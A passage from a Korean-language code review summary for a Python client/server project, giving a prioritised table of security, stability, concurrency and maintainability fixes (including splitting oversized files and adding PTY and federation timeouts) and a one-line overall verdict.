거대 단일 파일(`client.py` ~3,981줄·`serverio.py` 1,184줄·`model.py` 1,323줄·claude
`servermixin.py` 2,181줄)이 동시 편집 충돌 표면을 키운다 — 병렬 작업이 같은 파일의 다른 영역을
건드려도 버전 관리 edit/commit이 파일 전체를 잡아 미커밋 줄을 동반 게시할 수 있다. 완화는 코드보다
워크플로 게이트(게시 전 diff로 본인 hunk만인지 확인)이며, 코드 차원 추가 완화는 §5·§8의 거대 파일
분할과 동일한 처방이다.

---

## 10. 교차 종합 처방 (관점 횡단, 우선순위)

| # | 처방 | 관점 | 심각도 | 효과 |
|---|---|---|---|---|
| 1 | NEST 자동 승격 endpoint 직결 차단 + provenance 강화 | 보안 | H | 유일 실재 취약점 봉합 |
| 2 | `_remote_transport` proc try/finally 정리 + `LimitOverrunError` 포착 | 안정 | H | 좀비/fd 누수 차단(최고 ROI) |
| 3 | 송신 fan-out slow-consumer 타임아웃 + per-writer Lock | 동시 | H | 멀티 클라이언트 가용성 직결 |
| 4 | `Server` 베이스 합성 지연(`make_server()`) + `harness.running_app()` CM | 유지보수 | H | 테스트 거짓 실패 + 복붙 동시 해소 |
| 5 | 거대 파일 분할(`client.py` Mixin 물리 분리·`test_client.py` 기능 분할) | 유지/LLM/동시 | H | 3관점 부채 동시 완화 |
| 6 | PTY-host/federation read 타임아웃·keepalive | 안정 | M | 'wedge 영구 hang' 근원 봉합 |
| 7 | 코어 옵션 `_OPTS_KEYS` 테이블 통합 | 유지보수 | H | `usage_refresh_sec` 영속 버그 해결 |
| 8 | `_UnixPty.write` 잔여 루프 + EAGAIN 처리 | 안정 | H | 입력 무음 유실 차단 |
| 9 | 루트 온보딩 문서 신설 + 위젯 한글 리터럴 lint | LLM/유지 | M | 온보딩·i18n 누출 동시 |
| 10 | 날짜 로그 아카이브·durable 교훈 승격, 산문 숫자 → 불변식 | 유지보수 | M | 문서 rot 부채 정리 |

**한 줄 결론**: 코어 아키텍처(명시 디스패치·집중 훅 계약·단일 루프 동기 구조 변경·견고한 프로토콜/
파서/IPC·상시 퍼징)는 **이미 우수**하며 선행 감사 완화책도 실재한다. 남은 부채는 **두 갈래로 수렴**
한다 — (가) **거대 파일/God 클래스**(유지보수·LLM·동시 편집 충돌 동시 악화)와 (나) **out-of-process
경계(PTY-host·federation)의 실패 경로·타임아웃·송신 fan-out 견고성**. 보안은 NEST 자동 승격 1건만
잡으면 A급을 유지한다. 위 1~5번 착수 시 전 관점이 한 등급씩 올라간다.

---

## 관련 문서

- [[Code-Review]]
- [[Security-Audit]]
- [[Project-Overview]]
